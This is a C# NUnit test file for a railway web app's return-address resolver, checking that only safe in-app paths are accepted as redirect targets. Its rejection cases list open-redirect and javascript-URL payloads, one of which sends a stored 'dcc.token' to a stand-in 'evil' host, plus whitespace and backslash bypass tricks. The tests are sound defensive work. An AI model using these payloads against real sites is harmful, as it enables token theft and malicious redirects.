using DCCRailway.Web.Shell;

namespace DCCRailway.Web.Test;

[TestFixture]
public class ReturnAddressTests {
    private const string Base = "http://railway.test/";

    [TestCase("/status", "http://railway.test/status")]
    [TestCase("/status?x=1", "http://railway.test/status?x=1")]
    [TestCase("/", "http://railway.test/")]
    public void A_path_on_the_app_is_taken(string value, string expected) {
        Assert.That(ReturnAddress.Resolve(Base, value), Is.EqualTo(expected));
    }

    [TestCase("/javascript:alert(1)")]
    [TestCase("javascript:alert(1)")]
    [TestCase("/javascript:fetch('//evil/?'+localStorage['dcc.token'])")]
    [TestCase("/%20//evil.example")]
    [TestCase("/%09//evil.example")]
    [TestCase("/ //evil.example")]
    [TestCase("/\t//evil.example")]
    [TestCase("/\t\\evil")]
    [TestCase("//evil.example")]
    [TestCase("/\\evil.example")]
    [TestCase("https://evil.example/")]
    [TestCase("/a b")]
    [TestCase("/status\n")]
    [TestCase("/sta\ntus")]
    [TestCase("status")]
    [TestCase("")]
    [TestCase(null)]
    public void Anything_else_goes_home(string? value) {
        Assert.That(ReturnAddress.Resolve(Base, value), Is.EqualTo(Base));
    }

    [Test]
    public void A_path_is_on_the_app_even_when_the_app_is_not_at_the_root() {
        Assert.Multiple(() => {
            Assert.That(ReturnAddress.Resolve("http://railway.test/app/", "/status"), Is.EqualTo("http://railway.test/app/status"));
            Assert.That(ReturnAddress.Resolve("http://railway.test/app/", "/../other"), Is.EqualTo("http://railway.test/app/"), "never above the app");
        });
    }
}
